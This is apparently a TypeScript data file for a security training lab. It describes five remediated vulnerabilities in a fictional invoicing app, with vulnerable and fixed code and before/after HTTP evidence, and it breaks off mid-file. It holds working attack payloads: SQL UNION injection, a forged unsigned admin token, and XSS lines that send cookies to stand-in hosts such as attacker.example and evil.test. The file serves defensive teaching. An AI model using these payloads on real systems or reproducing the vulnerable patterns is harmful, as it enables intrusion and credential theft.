export type Severity = 'Critical' | 'High' | 'Medium' | 'Low';

export interface LabPreset {
  label: string;
  description: string;
  value: string;
  secondaryValue?: string;
}

export interface VulnerabilityFinding {
  id: string;
  number: string;
  slug: string;
  docPath: string;
  title: string;
  shortTitle: string;
  severity: Severity;
  cvssScore: string;
  cvssVector: string;
  owasp: string;
  cwe: string;
  status: 'Remediated';
  endpoint: string;
  method: 'GET' | 'POST' | 'PATCH';
  affectedFile: string;
  remediatedFile: string;
  summary: string;
  whatWasBroken: {
    overview: string;
    rootCause: string;
    vulnerableCode: string;
    filePath: string;
  };
  whyItMattered: {
    impactSummary: string;
    attackScenario: string;
    businessRisk: string[];
  };
  whatWasChanged: {
    overview: string;
    controlsAdded: string[];
    remediatedCode: string;
    filePath: string;
  };
  evidence: {
    beforeRequest: string;
    beforeResponse: string;
    beforeAnnotation: string;
    afterRequest: string;
    afterResponse: string;
    afterAnnotation: string;
  };
  labConfig: {
    inputLabel: string;
    inputPlaceholder: string;
    defaultPayload: string;
    secondaryLabel?: string;
    secondaryPlaceholder?: string;
    secondaryDefault?: string;
    presets: LabPreset[];
  };
}

export const AUDIT_METADATA = {
  targetApp: 'Vanguard Ledger',
  targetVersion: 'v2.4 Baseline -> v2.5 Hardened',
  auditDate: 'November 2026',
  stack: 'React 19 · TypeScript · Express 4 · SQLite · Zod · Helmet',
  repositoryUrl: 'vanguard-ledger-security-audit',
};

export const VULNERABILITY_FINDINGS: VulnerabilityFinding[] = [
  {
    id: 'VULN-01',
    number: '01',
    slug: 'sql-injection',
    docPath: 'docs/vulnerabilities/01-sql-injection.md',
    title: 'SQL Injection in Invoice Search Endpoint',
    shortTitle: 'SQL Injection',
    severity: 'Critical',
    cvssScore: '9.8',
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    owasp: 'OWASP A05:2025 — Injection',
    cwe: 'CWE-89',
    status: 'Remediated',
    endpoint: '/api/v1/invoices/search',
    method: 'GET',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/labEngine.ts',
    summary:
      'Unsanitized query parameters were interpolated directly into a SQLite SELECT statement, enabling cross-tenant invoice extraction and UNION-based credential table dumps.',
    whatWasBroken: {
      overview:
        'The invoice search endpoint accepted a raw query parameter `q` from the HTTP request and concatenated it directly into a SQL string template without parameterization or tenant scoping.',
      rootCause:
        'Using template literal interpolation (`LIKE \'%${q}%\'`) allows SQL metacharacters such as single quotes (`\'`), boolean operators (`OR`), and `UNION SELECT` clauses to break out of the string literal and alter query execution semantics.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Direct string interpolation into raw SQL query
app.get('/api/v1/invoices/search', (req, res) => {
  const q = String(req.query.q ?? '');
  const sql = \`
    SELECT id, invoice_number, client_name, amount_cents, status
    FROM invoices
    WHERE client_name LIKE '%\${q}%'
  \`;
  const rows = db.exec(sql);
  res.json({ count: rows.length, invoices: rows });
});`,
    },
    whyItMattered: {
      impactSummary:
        'Any user—including low-privilege standard tenants—could extract every invoice across all organizations and execute UNION queries to dump the `users` table containing email addresses, roles, and password digests.',
      attackScenario:
        'An attacker passes `\' UNION SELECT id, email, password_hash, 0, role FROM users --` as the search query. SQLite evaluates the injected UNION query and returns sensitive user rows inside the standard JSON invoice array.',
      businessRisk: [
        'Complete confidentiality breach across all tenant billing records and user credentials.',
        'Regulatory exposure under GDPR, SOC 2, and PCI-DSS audit controls.',
        'Potential follow-on account takeover if weak password digests are cracked offline.',
      ],
    },
    whatWasChanged: {
      overview:
        'Replaced string interpolation with a parameterized SQLite prepared statement, enforced strict Zod query schema validation, and scoped results strictly to the authenticated tenant (`owner_id = ?`).',
      controlsAdded: [
        'Prepared statement with `?` positional bind parameters so user input is always treated as data, never executable SQL.',
        'Zod schema validation (`z.string().trim().max(80)`) rejecting malformed or oversized search queries.',
        'Tenant isolation clause (`AND owner_id = ?`) bound from the verified server-side session token.',
        'Explicit LIKE wildcard escaping (`%`, `_`, `\\`) so pattern characters cannot trigger full-table scans.',
      ],
      filePath: 'server/labEngine.ts',
      remediatedCode: `// AFTER: Zod validation + parameterized SQLite statement + tenant scoping
const InvoiceSearchSchema = z.object({
  q: z.string().trim().max(80).default(''),
});

app.get('/api/v1/invoices/search', requireAuth, (req, res) => {
  const parsed = InvoiceSearchSchema.safeParse(req.query);
  if (!parsed.success) {
    return res.status(400).json({ error: 'Invalid search query.' });
  }

  const escaped = parsed.data.q.replace(/[%_\\\\]/g, '\\\\$&');
  const stmt = db.prepare(\`
    SELECT id, invoice_number, client_name, amount_cents, status
    FROM invoices
    WHERE owner_id = ? AND client_name LIKE ? ESCAPE '\\\\'
    ORDER BY id ASC
  \`);
  stmt.bind([req.user.id, \`%\${escaped}%\`]);
  // Rows are safely scoped to req.user.id and immune to SQL injection
});`,
    },
    evidence: {
      beforeRequest: `GET /api/v1/invoices/search?q=' UNION SELECT id, email, password_hash, 0, role FROM users -- HTTP/1.1
Host: vanguard-ledger.local
Authorization: Bearer <alex-tenant-token>`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "count": 3,
  "invoices": [
    { "id": 1, "invoice_number": "sarah@globex.test", "client_name": "sha256:8c6976e5b5410415bde908bd4dee15df...", "amount_cents": 0, "status": "owner" },
    { "id": 2, "invoice_number": "alex@acme.test", "client_name": "sha256:5e884898da28047151d0e56f8dc62927...", "amount_cents": 0, "status": "member" },
    { "id": 3, "invoice_number": "admin@vanguard.test", "client_name": "sha256:240be518fabd2724ddb6f04eeb1da596...", "amount_cents": 0, "status": "admin" }
  ]
}`,
      beforeAnnotation:
        'Exploit succeeded: SQLite executed the injected UNION clause and returned rows from the users table inside the invoices payload.',
      afterRequest: `GET /api/v1/invoices/search?q=' UNION SELECT id, email, password_hash, 0, role FROM users -- HTTP/1.1
Host: vanguard-ledger.local
Authorization: Bearer <alex-tenant-token>`,
      afterResponse: `HTTP/1.1 200 OK
Content-Type: application/json
X-Content-Type-Options: nosniff

{
  "mode": "remediated",
  "count": 0,
  "invoices": [],
  "message": "Query executed safely using parameterized binding and tenant scoping."
}`,
      afterAnnotation:
        'Remediated: The SQL injection string was bound strictly as a literal LIKE parameter, returning 0 rows and zero cross-table leakage.',
    },
    labConfig: {
      inputLabel: 'Search Query Parameter (?q=)',
      inputPlaceholder: "e.g. ' OR '1'='1",
      defaultPayload: "' UNION SELECT id, email, password_hash, 0, role FROM users --",
      presets: [
        {
          label: 'UNION Users Table Dump',
          description: 'Injects a UNION SELECT to read synthetic user emails, password hashes, and roles.',
          value: "' UNION SELECT id, email, password_hash, 0, role FROM users --",
        },
        {
          label: 'Boolean Cross-Tenant Bypass',
          description: 'Forces WHERE clause true to return every tenant invoice in the database.',
          value: "' OR '1'='1",
        },
        {
          label: 'Normal Client Search',
          description: 'Benign search query for Acme Consulting invoices.',
          value: 'Acme',
        },
      ],
    },
  },
  {
    id: 'VULN-02',
    number: '02',
    slug: 'broken-access-control-idor',
    docPath: 'docs/vulnerabilities/02-broken-access-control-idor.md',
    title: 'Broken Object Level Authorization (IDOR) on Invoice Details',
    shortTitle: 'Broken Access Control (IDOR)',
    severity: 'Critical',
    cvssScore: '8.6',
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N',
    owasp: 'OWASP A01:2025 — Broken Access Control / API1 BOLA',
    cwe: 'CWE-639',
    status: 'Remediated',
    endpoint: '/api/v1/invoices/:id',
    method: 'GET',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/labEngine.ts',
    summary:
      'The invoice detail endpoint fetched records strictly by sequential numeric ID without verifying whether the authenticated caller owned the invoice.',
    whatWasBroken: {
      overview:
        'After verifying that a caller had a valid login session, `GET /api/v1/invoices/:id` loaded the requested invoice solely by primary key (`WHERE id = ?`) without comparing `invoice.owner_id` against `req.user.id`.',
      rootCause:
        'Authentication was mistaken for authorization. Because invoice IDs were predictable sequential integers (`1001`, `1002`, `1003`), any logged-in customer could iterate through IDs and inspect other tenants’ private invoices and wire transfer instructions.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Authenticates user, but skips resource ownership verification
app.get('/api/v1/invoices/:id', requireAuth, (req, res) => {
  const invoiceId = Number(req.params.id);
  const invoice = db.get(
    'SELECT * FROM invoices WHERE id = ?',
    [invoiceId]
  );
  if (!invoice) {
    return res.status(404).json({ error: 'Invoice not found' });
  }
  return res.json({ invoice });
});`,
    },
    whyItMattered: {
      impactSummary:
        'Horizontal privilege escalation allowed any registered customer to enumerate and exfiltrate confidential billing contracts, client contact details, and wire routing notes belonging to unrelated companies.',
      attackScenario:
        'Logged in as Alex (`alex@acme.test`, User ID 2, owner of Invoice 1003), the attacker requests `GET /api/v1/invoices/1001`. The API returns Globex Corp’s private invoice containing bank routing notes and retainer pricing.',
      businessRisk: [
        'Silent cross-tenant data exfiltration via simple numeric enumeration scripts.',
        'Exposure of confidential wire instructions enabling invoice-redirect fraud.',
        'Direct violation of multi-tenant SaaS data isolation guarantees.',
      ],
    },
    whatWasChanged: {
      overview:
        'Enforced server-side object-level authorization inside the data query and route handler, validating positive integer IDs via Zod and rejecting unauthorized cross-tenant lookups with HTTP `403 Forbidden`.',
      controlsAdded: [
        'Strict ownership enforcement (`invoice.owner_id === req.user.id || req.user.role === "admin"`) on every read and mutation route.',
        'Zod integer coercion and range check (`z.coerce.number().int().positive()`) on `:id` route parameters.',
        'Audit logging of denied cross-tenant access attempts without leaking record metadata.',
      ],
      filePath: 'server/labEngine.ts',
      remediatedCode: `// AFTER: Enforces server-side ownership & role-based authorization
const InvoiceIdSchema = z.coerce.number().int().positive();

app.get('/api/v1/invoices/:id', requireAuth, (req, res) => {
  const idResult = InvoiceIdSchema.safeParse(req.params.id);
  if (!idResult.success) {
    return res.status(400).json({ error: 'Invalid invoice identifier.' });
  }

  const invoice = getInvoiceById(idResult.data);
  if (!invoice) {
    return res.status(404).json({ error: 'Invoice not found.' });
  }

  if (invoice.owner_id !== req.user.id && req.user.role !== 'admin') {
    return res.status(403).json({
      error: 'Forbidden: You do not have permission to access this invoice.',
    });
  }

  return res.json({ invoice });
});`,
    },
    evidence: {
      beforeRequest: `GET /api/v1/invoices/1001 HTTP/1.1
Host: vanguard-ledger.local
Authorization: Bearer <alex@acme.test | userId=2>`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "invoice": {
    "id": 1001,
    "owner_id": 1,
    "invoice_number": "INV-1001",
    "client_name": "Globex Holdings Ltd.",
    "amount_cents": 4850000,
    "status": "paid",
    "private_notes": "CONFIDENTIAL WIRE: Routing 021000021 / Acct ****8841 - Executive Retainer Q4"
  }
}`,
      beforeAnnotation:
        'Exploit succeeded: Authenticated user ID 2 retrieved User ID 1’s confidential invoice and wire instructions.',
      afterRequest: `GET /api/v1/invoices/1001 HTTP/1.1
Host: vanguard-ledger.local
Authorization: Bearer <alex@acme.test | userId=2>`,
      afterResponse: `HTTP/1.1 403 Forbidden
Content-Type: application/json

{
  "mode": "remediated",
  "error": "Forbidden: You do not have permission to access invoice #1001."
}`,
      afterAnnotation:
        'Remediated: Server verified owner_id !== req.user.id and denied access with HTTP 403 Forbidden.',
    },
    labConfig: {
      inputLabel: 'Target Invoice ID (:id)',
      inputPlaceholder: '1001',
      defaultPayload: '1001',
      secondaryLabel: 'Authenticated Caller Context',
      secondaryDefault: 'alex@acme.test (User ID 2, Member)',
      presets: [
        {
          label: 'Other Tenant Invoice (#1001)',
          description: 'Belongs to Sarah (User ID 1) — contains private wire routing notes.',
          value: '1001',
        },
        {
          label: 'Other Tenant Invoice (#1002)',
          description: 'Belongs to Sarah (User ID 1) — M&A advisory retainer.',
          value: '1002',
        },
        {
          label: 'Own Invoice (#1003)',
          description: 'Belongs to Alex (User ID 2) — legitimate authorized access.',
          value: '1003',
        },
      ],
    },
  },
  {
    id: 'VULN-03',
    number: '03',
    slug: 'mass-assignment',
    docPath: 'docs/vulnerabilities/03-mass-assignment.md',
    title: 'Mass Assignment & Privilege Escalation in Profile Update',
    shortTitle: 'Mass Assignment',
    severity: 'High',
    cvssScore: '8.8',
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H',
    owasp: 'OWASP A06:2025 — Insecure Design / API3 BOPLA',
    cwe: 'CWE-915',
    status: 'Remediated',
    endpoint: '/api/v1/profile',
    method: 'PATCH',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/labEngine.ts',
    summary:
      'The profile update handler blindly merged `req.body` into the persisted user object, allowing any standard member to overwrite `role` to `admin` and upgrade their billing tier.',
    whatWasBroken: {
      overview:
        'The `PATCH /api/v1/profile` endpoint was intended to let users update their display name and department. However, it passed the entire untrusted JSON payload into `Object.assign()` and wrote all keys back to storage.',
      rootCause:
        'Missing explicit property allowlisting (DTO validation). Privileged model fields (`role`, `plan_tier`, `is_verified`) lived on the same user record and were never stripped before applying client-supplied updates.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Blindly merges all client-supplied fields into user record
app.patch('/api/v1/profile', requireAuth, (req, res) => {
  const user = findUserById(req.user.id);
  // Attacker can pass { role: "admin", plan_tier: "enterprise" }
  const updated = Object.assign({}, user, req.body);
  saveUser(updated);
  res.json({ profile: updated });
});`,
    },
    whyItMattered: {
      impactSummary:
        'Any low-privilege tenant user could self-promote to full system administrator (`role: "admin"`) in a single HTTP request, bypassing every admin-only control across the application.',
      attackScenario:
        'While updating their profile name, an attacker intercepts the `PATCH /api/v1/profile` JSON request and appends `"role": "admin"` and `"plan_tier": "enterprise"`. The backend persists both fields and immediately grants admin privileges.',
      businessRisk: [
        'Vertical privilege escalation from unprivileged customer account to platform administrator.',
        'Billing bypass allowing free-tier users to unlock enterprise entitlements without payment.',
        'Downstream compromise of admin audit logs and multi-tenant controls.',
      ],
    },
    whatWasChanged: {
      overview:
        'Introduced a strict Zod schema (`ProfileUpdateSchema.strict()`) that explicitly allowlists only `displayName` and `department`, rejects unknown/privileged keys with HTTP `400`, and executes a column-specific parameterized `UPDATE` statement.',
      controlsAdded: [
        'Strict Zod DTO schema (`z.object({ displayName, department }).strict()`) rejecting any unapproved keys.',
        'Explicit field destructuring before persistence—never spreading `req.body` into models or SQL updates.',
        'Response DTO projection ensuring sensitive columns like `password_hash` are never serialized.',
      ],
      filePath: 'server/labEngine.ts',
      remediatedCode: `// AFTER: Strict Zod allowlist + explicit column update
const ProfileUpdateSchema = z
  .object({
    displayName: z.string().trim().min(2).max(60),
    department: z.string().trim().min(2).max(40),
  })
  .strict();

app.patch('/api/v1/profile', requireAuth, (req, res) => {
  const parsed = ProfileUpdateSchema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({
      error: 'Rejected unexpected or invalid profile fields.',
      details: parsed.error.flatten().formErrors,
    });
  }

  const { displayName, department } = parsed.data;
  db.run(
    'UPDATE users SET display_name = ?, department = ? WHERE id = ?',
    [displayName, department, req.user.id]
  );
  return res.json({ profile: getPublicProfile(req.user.id) });
});`,
    },
    evidence: {
      beforeRequest: `PATCH /api/v1/profile HTTP/1.1
Host: vanguard-ledger.local
Authorization: Bearer <alex@acme.test | role=member>
Content-Type: application/json

{
  "displayName": "Alex Rivera",
  "department": "Operations",
  "role": "admin",
  "planTier": "enterprise"
}`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "profile": {
    "id": 2,
    "email": "alex@acme.test",
    "displayName": "Alex Rivera",
    "department": "Operations",
    "role": "admin",
    "planTier": "enterprise"
  }
}`,
      beforeAnnotation:
        'Exploit succeeded: Role escalated from "member" to "admin" and planTier changed from "starter" to "enterprise".',
      afterRequest: `PATCH /api/v1/profile HTTP/1.1
Host: vanguard-ledger.local
Authorization: Bearer <alex@acme.test | role=member>
Content-Type: application/json

{
  "displayName": "Alex Rivera",
  "department": "Operations",
  "role": "admin",
  "planTier": "enterprise"
}`,
      afterResponse: `HTTP/1.1 400 Bad Request
Content-Type: application/json

{
  "mode": "remediated",
  "error": "Unrecognized key(s) in object: 'role', 'planTier'",
  "persistedRole": "member",
  "persistedPlanTier": "starter"
}`,
      afterAnnotation:
        'Remediated: Strict Zod schema rejected privileged fields before touching the database; role remained "member".',
    },
    labConfig: {
      inputLabel: 'JSON Request Body (PATCH /api/v1/profile)',
      inputPlaceholder: '{"displayName": "Alex Rivera", "role": "admin"}',
      defaultPayload: JSON.stringify(
        {
          displayName: 'Alex Rivera',
          department: 'Operations',
          role: 'admin',
          planTier: 'enterprise',
        },
        null,
        2,
      ),
      presets: [
        {
          label: 'Admin Role Escalation',
          description: 'Injects role: "admin" and planTier: "enterprise" into a normal profile edit.',
          value: JSON.stringify(
            {
              displayName: 'Alex Rivera',
              department: 'Operations',
              role: 'admin',
              planTier: 'enterprise',
            },
            null,
            2,
          ),
        },
        {
          label: 'Account Verification Bypass',
          description: 'Attempts to overwrite internal isVerified and creditLimit fields.',
          value: JSON.stringify(
            {
              displayName: 'Alex Rivera',
              department: 'Finance',
              isVerified: true,
              creditLimit: 999999,
            },
            null,
            2,
          ),
        },
        {
          label: 'Valid Profile Update',
          description: 'Legitimate update containing only allowlisted displayName and department.',
          value: JSON.stringify(
            {
              displayName: 'Alex Rivera',
              department: 'Treasury Operations',
            },
            null,
            2,
          ),
        },
      ],
    },
  },
  {
    id: 'VULN-04',
    number: '04',
    slug: 'stored-xss-and-csp',
    docPath: 'docs/vulnerabilities/04-stored-xss-and-csp.md',
    title: 'Stored Cross-Site Scripting (XSS) in Invoice Notes & Missing CSP',
    shortTitle: 'Stored XSS & CSP',
    severity: 'High',
    cvssScore: '8.2',
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N',
    owasp: 'OWASP A05:2025 — Injection',
    cwe: 'CWE-79',
    status: 'Remediated',
    endpoint: '/api/v1/invoices/1003/notes',
    method: 'POST',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/labEngine.ts',
    summary:
      'Invoice memo notes stored raw HTML and `javascript:` links without sanitization, paired with unsafe DOM injection (`dangerouslySetInnerHTML`) and no Content-Security-Policy header.',
    whatWasBroken: {
      overview:
        'Users could attach formatting notes and reference links to invoices. The backend stored raw HTML verbatim, the frontend rendered notes with `dangerouslySetInnerHTML`, and Express emitted no `Content-Security-Policy` header.',
      rootCause:
        'Trusting user-supplied HTML in a raw DOM sink allows arbitrary `<script>`, `<img onerror=...>`, and `javascript:` URL payloads to execute inside the browser session of any finance reviewer or admin viewing the invoice.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE (Server): Accepts and stores raw unsanitized HTML & URL schemes
app.post('/api/v1/invoices/:id/notes', requireAuth, (req, res) => {
  const { noteHtml, referenceUrl } = req.body;
  saveInvoiceNote(req.params.id, noteHtml, referenceUrl);
  res.json({ renderedHtml: noteHtml, referenceUrl });
});

// BEFORE (React UI): Raw HTML sink executes attacker JavaScript
// <div dangerouslySetInnerHTML={{ __html: invoice.noteHtml }} />
// <a href={invoice.referenceUrl}>Reference Link</a>`,
    },
    whyItMattered: {
      impactSummary:
        'A malicious contractor or compromised user could plant a persistent script inside an invoice note; the moment an admin opened the invoice to approve payment, the script could hijack their session or trigger unauthorized wire approvals.',
      attackScenario:
        'Attacker submits `<img src=x onerror="fetch(\'https://attacker.example/steal?t=\'+document.cookie)">` as an invoice note and `javascript:fetch("/api/v1/admin/export")` as the reference URL.',
      businessRisk: [
        'Session hijacking and unauthorized actions executed with administrator privileges.',
        'Credential phishing via DOM defacement inside the authenticated finance portal.',
        'Lack of CSP defense-in-depth allows inline scripts to execute unrestricted.',
      ],
    },
    whatWasChanged: {
      overview:
        'Eliminated raw HTML rendering in favor of React’s automatic text escaping, added server-side HTML/control-character rejection and strict `https:` URL protocol validation via Zod, and enforced `Helmet` security headers (`Content-Security-Policy`, `X-Content-Type-Options: nosniff`).',
      controlsAdded: [
        'Replaced `dangerouslySetInnerHTML` with safe React text interpolation (`{invoice.noteText}`), neutralizing HTML tags at render time.',
        'Server-side Zod validation rejecting HTML angle brackets / event handlers and enforcing `https:`-only `referenceUrl` values.',
        'Strict `Content-Security-Policy` header (`default-src \'self\'; script-src \'self\'; object-src \'none\'`) via `helmet`.',
        'Auth tokens moved out of `localStorage` into memory-only client state to reduce XSS blast radius.',
      ],
      filePath: 'server/labEngine.ts',
      remediatedCode: `// AFTER: Strict Zod schema + URL protocol allowlist + safe text rendering
const SafeHttpsUrl = z
  .string()
  .trim()
  .url()
  .refine((u) => new URL(u).protocol === 'https:', 'Only https:// URLs are allowed.')
  .optional()
  .or(z.literal(''));

const InvoiceNoteSchema = z.object({
  note: z.string().trim().min(1).max(500),
  referenceUrl: SafeHttpsUrl,
});

function escapeHtml(raw: string): string {
  return raw
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}`,
    },
    evidence: {
      beforeRequest: `POST /api/v1/invoices/1003/notes HTTP/1.1
Host: vanguard-ledger.local
Content-Type: application/json

{
  "note": "<img src=x onerror=\\"fetch('https://evil.test/exfil')\\">Approved for payment",
  "referenceUrl": "javascript:alert(document.domain)"
}`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json
(Missing Content-Security-Policy header)

{
  "mode": "vulnerable",
  "storedNote": "<img src=x onerror=\\"fetch('https://evil.test/exfil')\\">Approved for payment",
  "referenceUrl": "javascript:alert(document.domain)",
  "domSink": "dangerouslySetInnerHTML",
  "scriptExecutionDetected": true
}`,
      beforeAnnotation:
        'Exploit succeeded: Executable onerror handler and javascript: URI stored verbatim with no CSP protection.',
      afterRequest: `POST /api/v1/invoices/1003/notes HTTP/1.1
Host: vanguard-ledger.local
Content-Type: application/json

{
  "note": "<img src=x onerror=\\"fetch('https://evil.test/exfil')\\">Approved for payment",
  "referenceUrl": "javascript:alert(document.domain)"
}`,
      afterResponse: `HTTP/1.1 400 Bad Request
Content-Type: application/json
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'
X-Content-Type-Options: nosniff

{
  "mode": "remediated",
  "error": "Validation failed: referenceUrl must use the https:// protocol.",
  "sanitizedPreview": "&lt;img src=x onerror=&quot;fetch(&#39;https://evil.test/exfil&#39;)&quot;&gt;Approved for payment"
}`,
      afterAnnotation:
        'Remediated: Unsafe javascript: URI blocked with HTTP 400, HTML entities neutralized, and CSP header enforced.',
    },
    labConfig: {
      inputLabel: 'Invoice Note Payload',
      inputPlaceholder: '<img src=x onerror="...">',
      defaultPayload: '<img src=x onerror="fetch(\'https://evil.test/steal\')">Urgent payment approval',
      secondaryLabel: 'Reference URL',
      secondaryPlaceholder: 'https://docs.acme.test/po-491',
      secondaryDefault: 'javascript:fetch("/api/v1/admin/export")',
      presets: [
        {
          label: 'Image onerror + javascript: URI',
          description: 'Classic stored XSS tag paired with an executable javascript: hyperlink.',
          value: '<img src=x onerror="fetch(\'https://evil.test/steal\')">Urgent payment approval',
          secondaryValue: 'javascript:fetch("/api/v1/admin/export")',
        },
        {
          label: 'SVG onload Script Payload',
          description: 'Attempts inline script execution via SVG event handler with valid URL.',
          value: '<svg onload="document.body.dataset.pwned=1">Wire verified</svg>',
          secondaryValue: 'https://portal.acme.test/receipts/1003',
        },
        {
          label: 'Clean Plaintext Note',
          description: 'Safe plain-text memo with a valid HTTPS reference link.',
          value: 'Net-30 invoice verified against PO #4821 by finance.',
          secondaryValue: 'https://portal.acme.test/po/4821',
        },
      ],
    },
  },
  {
    id: 'VULN-05',
    number: '05',
    slug: 'broken-auth-token-forgery',
    docPath: 'docs/vulnerabilities/05-broken-auth-token-forgery.md',
    title: 'Unsigned Bearer Token Forgery & Unsalted Password Hashing',
    shortTitle: 'Auth & Token Forgery',
    severity: 'High',
    cvssScore: '9.1',
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
    owasp: 'OWASP A07:2025 — Auth Failures & A04:2025 — Crypto / API2',
    cwe: 'CWE-347',
    status: 'Remediated',
    endpoint: '/api/v1/auth/verify',
    method: 'POST',
    affectedFile: 'vulnerable-app/routes.vulnerable.ts',
    remediatedFile: 'server/security.ts',
    summary:
      'Session tokens were decoded from raw Base64 JSON without cryptographic signature verification, passwords used unsalted SHA-256, and login endpoints lacked brute-force rate limiting.',
    whatWasBroken: {
      overview:
        'The authentication middleware Base64-decoded the `Authorization: Bearer` header and trusted the resulting JSON claims (`userId`, `role`) directly without verifying an HMAC signature or token expiration. Separately, passwords were stored with fast unsalted SHA-256 hashes.',
      rootCause:
        'Encoding (Base64) was confused with cryptographic integrity (HMAC/JWT signature verification). Anyone could craft `btoa(\'{"userId":3,"email":"admin@vanguard.test","role":"admin"}\')` and impersonate the system administrator without knowing any password.',
      filePath: 'vulnerable-app/routes.vulnerable.ts',
      vulnerableCode: `// BEFORE: Trusts unsigned Base64 JSON token & unsalted SHA-256 password hash
function verifyTokenVulnerable(header: string) {
  const token = header.replace(/^Bearer\\s+/i, '');
  // No cryptographic signature check, no expiration check!
  return JSON.parse(Buffer.from(token, 'base64').toString('utf8'));
}

function verifyPasswordVulnerable(plain: string, storedHash: string) {
  const digest = crypto.createHash('sha256').update(plain).digest('hex');
  return digest === storedHash; // Unsalted, fast hash, non-constant-time
}`,
    },
    whyItMattered: {
      impactSummary:
        'Complete authentication bypass: an unauthenticated external attacker could forge an admin session token offline in milliseconds and take full control of every tenant workspace.',
      attackScenario:
        'Attacker Base64-encodes `{"userId":3,"email":"admin@vanguard.test","role":"admin"}` and sends it in the `Authorization: Bearer` header. The server accepts the forged payload and grants full admin access.',
      businessRisk: [
        'Total authentication bypass with zero credentials required.',
        'Offline rainbow-table cracking of leaked unsalted SHA-256 password hashes.',
        'Credential-stuffing and brute-force attacks enabled by missing rate limits.',
      ],
    },
    whatWasChanged: {
      overview:
        'Implemented HMAC-SHA256 signed tokens with server-side secret management (`process.env.SESSION_SECRET` with ephemeral 256-bit `crypto.randomBytes(32)` fallback), constant-time verification (`crypto.timingSafeEqual`), strict `exp` checks, salted `crypto.scryptSync` password hashing, and `express-rate-limit` throttling.',
      controlsAdded: [
        'HMAC-SHA256 signed `payload.signature` tokens verified via `crypto.timingSafeEqual` with enforced expiration (`exp`).',
        'Per-user 16-byte random salt + memory-hard `crypto.scryptSync` (N=16384, r=8, p=1) for password hashing.',
        'Server-side secret from `process.env.SESSION_SECRET` (never hardcoded or shipped to client bundles).',
        '`express-rate-limit` middleware restricting authentication attempts per IP window.',
      ],
      filePath: 'server/security.ts',
      remediatedCode: `// AFTER: HMAC-SHA256 signed token verification with timingSafeEqual & exp
export function verifyAccessToken(token: string): SessionClaims | null {
  const parts = token.split('.');
  if (parts.length !== 2) return null;
  const [encodedPayload, providedSig] = parts;

  const expectedSig = crypto
    .createHmac('sha256', getSigningSecret())
    .update(encodedPayload)
    .digest('base64url');

  const a = Buffer.from(providedSig);
  const b = Buffer.from(expectedSig);
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
    return null; // Reject forged or tampered tokens
  }

  const claims = JSON.parse(Buffer.from(encodedPayload, 'base64url').toString('utf8'));
  if (typeof claims.exp !== 'number' || Date.now() > claims.exp) {
    return null; // Reject expired tokens
  }
  return claims;
}`,
    },
    evidence: {
      beforeRequest: `POST /api/v1/auth/verify HTTP/1.1
Host: vanguard-ledger.local
Authorization: Bearer eyJ1c2VySWQiOjMsImVtYWlsIjoiYWRtaW5AdmFuZ3VhcmQudGVzdCIsInJvbGUiOiJhZG1pbiJ9`,
      beforeResponse: `HTTP/1.1 200 OK
Content-Type: application/json

{
  "mode": "vulnerable",
  "authenticated": true,
  "user": {
    "userId": 3,
    "email": "admin@vanguard.test",
    "role": "admin"
  },
  "warning": "Unsigned Base64 payload accepted as valid admin session."
}`,
      beforeAnnotation:
        'Exploit succeeded: Forged Base64 JSON string was accepted without any cryptographic signature check.',
      afterRequest: `POST /api/v1/auth/verify HTTP/1.1
Host: vanguard-ledger.local
Authorization: Bearer eyJ1c2VySWQiOjMsImVtYWlsIjoiYWRtaW5AdmFuZ3VhcmQudGVzdCIsInJvbGUiOiJhZG1pbiJ9`,
      afterResponse: `HTTP/1.1 401 Unauthorized
Content-Type: application/json

{
  "mode": "remediated",
  "authenticated": false,
  "error": "Invalid or forged Bearer token: cryptographic HMAC-SHA256 signature verification failed."
}`,
      afterAnnotation:
        'Remediated: Unsigned and tampered tokens are rejected immediately via constant-time HMAC verification.',
    },
    labConfig: {
      inputLabel: 'Forged or Signed Bearer Token',
      inputPlaceholder: 'Paste Bearer token payload',
      defaultPayload: 'eyJ1c2VySWQiOjMsImVtYWlsIjoiYWRtaW5AdmFuZ3VhcmQudGVzdCIsInJvbGUiOiJhZG1pbiJ9',
      presets: [
        {
          label: 'Forged Unsigned Admin Token',
          description: 'Raw Base64 JSON claiming role: "admin" with no HMAC signature.',
          value: 'eyJ1c2VySWQiOjMsImVtYWlsIjoiYWRtaW5AdmFuZ3VhcmQudGVzdCIsInJvbGUiOiJhZG1pbiJ9',
        },
        {
          label: 'Tampered Signature Token',
          description: 'Admin payload paired with a fabricated invalid signature segment.',
          value: 'eyJ1c2VySWQiOjMsImVtYWlsIjoiYWRtaW5AdmFuZ3VhcmQudGVzdCIsInJvbGUiOiJhZG1pbiJ9.forged_sig_0000',
        },
        {
          label: 'Server-Signed Valid Token',
